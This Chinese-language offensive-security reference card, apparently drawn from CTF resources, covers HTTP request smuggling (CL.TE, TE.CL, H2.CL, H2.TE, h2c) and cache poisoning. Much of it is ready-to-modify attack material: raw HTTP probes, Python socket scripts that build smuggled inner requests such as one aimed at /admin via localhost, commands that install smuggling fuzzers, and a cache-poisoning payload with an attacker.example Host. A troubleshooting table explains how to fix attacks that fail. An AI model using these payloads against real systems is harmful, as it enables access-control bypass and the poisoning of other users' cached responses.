---
id: http-smuggling-and-cache-poisoning
title: "HTTP 请求走私与缓存污染：CL.TE/TE.CL/H2.CL 探测与前置条件"
category: 01-Web
subcategory: smuggling
granularity: payload
summary: "CL.TE/TE.CL/H2.CL 走私探测、判据与缓存污染前置条件。"
prerequisites:
  - "请求链至少两层 HTTP 解析器（CDN/WAF/反代 → 源站），且双方对 CL、TE 或 H2→H1 降级的处理不一致。"
  - "前端保留连接复用，或存在共享缓存/请求隧道可观察；攻击请求与受害请求会落到同一上游连接。"
  - "可发送原始字节并关闭自动 Content-Length 重算、换行规范化；H2 场景需能强制明文降级或非法字段。"
  - "缓存污染还要求目标路径可缓存，且攻击者能用目标缓存键对应的 URL 触发并验证单一 canary 条目。"
reliability: medium
tags: [http-smuggling, desync, clte, tecl, tete, cl0, te0, h2-cl, h2-te, cache-poisoning, request-tunnelling, request-queue-poisoning, h2c, nginx, haproxy, aws-alb, auth-bypass, cve-2023-25690, cve-2023-25950]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Request Smuggling/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/http-request-smuggling/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/h2c-smuggling.md"
---
## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）
| 变体 | 前端规则 | 后端规则 | 最小探针/判据 |
|---|---|---|---|
| CL.TE | `Content-Length` | `Transfer-Encoding: chunked` | `CL=4`、TE chunked，body `1\r\nA\r\n0\r\n\r\n`；前端按 4 字节截断，后端等下一块，出现超时/延迟 |
| TE.CL | `Transfer-Encoding` | `Content-Length` | `CL=6`、TE chunked，body `0\r\n\r\nX`；前端结束 body，后端按 6 字节等后续数据 |
| TE.TE | 支持 TE 但对字段变形处理不同 | 支持 TE 但忽略/不同解析 | `Transfer-Encoding: xchunked`、`: chunked` 前后空格、重复头、tab、折行；退化成 CL.TE 或 TE.CL |
| H2.CL | HTTP/2 stream/frame | `Content-Length` | 仅 H2→H1 降级时：前端转发过小的 CL，后端把 DATA 剩余字节当新请求；H2 端校验 CL 时会失败 |
| H2.TE | HTTP/2 stream | `Transfer-Encoding: chunked` | 前端把非法 `transfer-encoding` 字段透传到 H1 源站；DATA 里放 `0\r\n\r\n` 后再接 H1 请求 |
| H2.0 / CL.0 | H2 或 CL | 后端把请求当无 body/忽略 body | 端点提前响应或不读 body；剩余“body”成为下一条请求，需测试具体静态/重定向路径 |
| 分块扩展变体 | 按 CRLF/分块扩展解析 | 另一套 lenient 解析 | `TERM.EXT`、`SPILL.TERM` 等“funky chunks”；前端把 chunk 扩展中的裸 `\n` 当行尾时可触发 |
| h2c 升级 | 转发 `Connection: Upgrade` + `Upgrade: h2c` | 源站支持明文 HTTP/2 | `Upgrade: h2c`、`HTTP2-Settings: ...`、`Connection: Upgrade, HTTP2-Settings` 三头齐全；升级后 RAW H2 帧绕过逐请求规则 |

识别辅助：对同一路径做基线，再只改变一个 framing 元素；Burp 关闭 `Update Content-Length` 与 `Normalize HTTP/1 line endings`。H2 降级用 `curl -v --http2 https://TARGET` 或 `openssl s_client -alpn h2 -connect TARGET:443` 判断 edge 是否说 H2；响应出现源站风格的 `400 Bad chunk`/解析错误，说明下游是 H1 解析器。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）
- **单一解析器不产生走私**：价值来自 front-end/back-end（或 CDN→反代→源站）的边界。前端相信一个长度字段、后端相信另一个，或降级时两套规则不一致，才会让一条客户端请求变成多条后端请求。
- **时间差只是线索**：延迟可能来自超时策略、WAF、后端反压或正常业务；必须再做“可控交叉污染”验证——在另一条连接发起正常请求，观察其响应是否被改写成 404/505/反射内容。同连接里直接 pipeline 两个合法请求的“双响应”是假阳性。
- **连接复用与亲和性**：跨用户影响要求被污染字节留在源站连接队列，下一条请求复用同一连接；前端轮询、一请求一连接、按 URL 分流都会降低命中。攻击连接与确认连接要分开；负载均衡环境需重试并匹配相同 URL/参数。
- **H2 的边界**：纯 HTTP/2 到源站时帧长明确，经典 CL/TE 走私不成立；漏洞点在 edge 终止 H2 后降级为 H1。H2.CL 依赖前端把与 DATA 长度不一致的 CL 透传或重建错长度；H2.TE 依赖前端放过 H2 禁用的 `transfer-encoding` 字段并在降级时写出。合规代理会在入口报 PROTOCOL_ERROR。
- **原始字节约束**：TE 头变形（前后空格、大小写、重复头、tab、裸 LF）取决于实现；分块大小是十六进制，块数据后必须 CRLF，终止块是 `0\r\n\r\n`。长度与字节数不匹配时先算字节，再调整头。
- **缓存污染前置**：前端存在缓存且该 URL 可缓存（看 `Age`/`X-Cache`/`Cache-Control`），攻击者能让被污染响应落到目标缓存键；通常需要把“内层请求行”与缓存键/受害者路径拼起来，或借助同站跳转到开放重定向，使缓存保存攻击者内容。只污染自己带随机 cache-buster 的 URL 属于自证，不等于影响其他用户。
- **请求隧道与队列投毒分开**：上游不复用连接时，仍可利用嵌套响应/`HEAD` 不读 body 的代理行为观察请求隧道；出现完整嵌套 H1 状态行才是更强的解析差异证据。h2c 需前端同时转发 `Connection: Upgrade` 与 `Upgrade: h2c`、源站支持 cleartext H2，升级后可能变成裸 TCP 隧道。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）
### 1) 原始 HTTP/1 探测：先测时间差，再看 400/505 差异

```http
# CL.TE probe
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 4

1
A
0

# TE.CL probe（另起一条连接发送）
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 6

0
X
```

```python
import socket, time
HOST, PORT = "TARGET", 80

def raw(data, timeout=8):
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    t0 = time.time(); s.sendall(data); s.settimeout(timeout); out = b""
    try:
        while True:
            part = s.recv(65535)
            if not part: break
            out += part
    except socket.timeout:
        pass
    s.close(); return round(time.time() - t0, 2), out

clte = (b"POST / HTTP/1.1\r\nHost: " + HOST.encode() +
        b"\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\nContent-Length: 4\r\n\r\n"
        b"1\r\nA\r\n0\r\n\r\n")
tecl = (b"POST / HTTP/1.1\r\nHost: " + HOST.encode() +
        b"\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\nContent-Length: 6\r\n\r\n"
        b"0\r\n\r\nX")
for name, payload in (("CL.TE", clte), ("TE.CL", tecl)):
    elapsed, data = raw(payload)
    print(name, elapsed, data.split(b"\r\n", 1)[0])
```

### 2) 构造 CL.TE / TE.CL 内层请求（自动算长度）

```python
def clte(inner: bytes) -> bytes:
    body = b"0\r\n\r\n" + inner                 # 前端 CL 吞下全部；后端 TE 在 0 块结束
    return (b"POST / HTTP/1.1\r\nHost: " + HOST.encode() +
            b"\r\nConnection: keep-alive\r\nTransfer-Encoding: chunked\r\n" +
            b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)

def tecl(inner: bytes) -> bytes:
    size = format(len(inner), "x").encode()     # 十六进制 chunk size
    body = size + b"\r\n" + inner + b"\r\n0\r\n\r\n"
    return (b"POST / HTTP/1.1\r\nHost: " + HOST.encode() +
            b"\r\nConnection: keep-alive\r\nTransfer-Encoding: chunked\r\n" +
            b"Content-Length: " + str(len(size) + 2).encode() + b"\r\n\r\n" + body)

inner = b"GET /admin HTTP/1.1\r\nHost: localhost\r\nContent-Length: 10\r\n\r\nx="
elapsed, data = raw(clte(inner))
print(elapsed, data[:400])
```

```text
CL.TE 利用要点：前端按 CL 全文转发；后端按 TE 在 0 块后把 inner 当作新请求。
TE.CL 利用要点：后端只按 CL 读走 size 行，inner 从下一条请求开始；前端仍按 TE 读完整个 chunked。
内层 Host 可按同站/内网路由改动；GET /admin 只是授权靶场占位，先打可控路径确认。
```

### 3) H2.CL / H2.TE 降级与工具

```http
# H2.TE：DATA 中的 \r\n 是真实 CRLF
:method: POST
:path: /login
:scheme: https
:authority: TARGET
transfer-encoding: chunked

0\r\n\r\nGET /probe HTTP/1.1\r\nHost: TARGET\r\nX: x

# H2.CL：前端转发过小 CL，DATA 比 5 多出的字节成为下一请求
:method: POST
:path: /
:scheme: https
:authority: TARGET
content-length: 5

helloGET /probe HTTP/1.1\r\nHost: TARGET\r\n\r\n
```

```bash
# 普通客户端会校验/规范化这些字段，改用专用工具
go install github.com/neex/http2smugl@latest
http2smugl detect https://TARGET
go install github.com/moopinger/smugglefuzz@latest
smugglefuzz scan -u https://TARGET --confirm
```

### 4) 缓存污染的“唯一 canary”条目验证

```python
# 接上文的 raw/clte：内层请求和 Content-Length 由 Python 自动对齐，避免手算错
inner = (b"GET /unique-canary HTTP/1.1\r\nHost: attacker.example\r\n"
         b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 10\r\n\r\nx=1")
elapsed, data = raw(clte(inner))
print(elapsed, data[:300])
```

```bash
# 只观察唯一路径，避免碰共享业务键；若命中，检查缓存层先于源站
curl -si "https://TARGET/unique-canary" | grep -iE '^HTTP/|^age:|^x-cache:|^location:|^content-length:'
curl -si "https://TARGET/unique-canary" | grep -iE '^age:|^x-cache:'
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 探针立即返回 400/无延迟 | 客户端或代理已重算 CL、统一换行、过滤冲突 TE/CL；目标端不是预期的两套解析器 | 改用原始 socket/关闭 Burp 自动修正；逐项试 TE 变形与 `Transfer-Encoding: chunked` 重复/折行；确认前置代理和源站产品版本 |
| 有延迟但没有交叉影响 | 只是超时/慢响应；前端不复用上游；攻击连接与验证连接不同源；负载均衡 | 做独立连接的正常 URL 对照；固定 Host/URL；重试并抓响应首行；对不复用场景改测请求隧道或缓存影响 |
| H2 请求被 PROTOCOL_ERROR 结束 | H2 入口校验 CL 与 DATA 一致，或拦截 `transfer-encoding` 字段 | 改在 H2→H1 降级点测；用 Burp 强制 H2/ALPN override；使用 `http2smugl` 发送合法 H2 帧后再注入，不用 curl 携带非法头 |
| 内层 `/admin` 没出现或自己的探针被吞 | TE.CL 的 chunk size/CL 算错；内层请求缺 Host 或终止 CRLF；CL 被自动更新 | 用上方生成函数重算；确认 chunk size 十六进制、每个块尾 CRLF、终止 `0\r\n\r\n`；关闭自动格式化；在单连接 Burp 复现 |
| 缓存没有变化 | 响应 `Cache-Control: no-store/private`；缓存键带随机参数；请求没走共享缓存；命中是自证 | 先找静态可缓存路径并记录基线 `Age`/`X-Cache`；去掉 cache-buster；只对唯一 canary 验证，确认不是本地浏览器缓存 |
| 一次成功后后续异常 | 队列中残留字节；后端连接被关闭或重置；污染影响持续 | 重新建立干净连接做对照；先只走私一条唯一路径；验证结束停止继续灌流量，避免残留影响其他请求 |
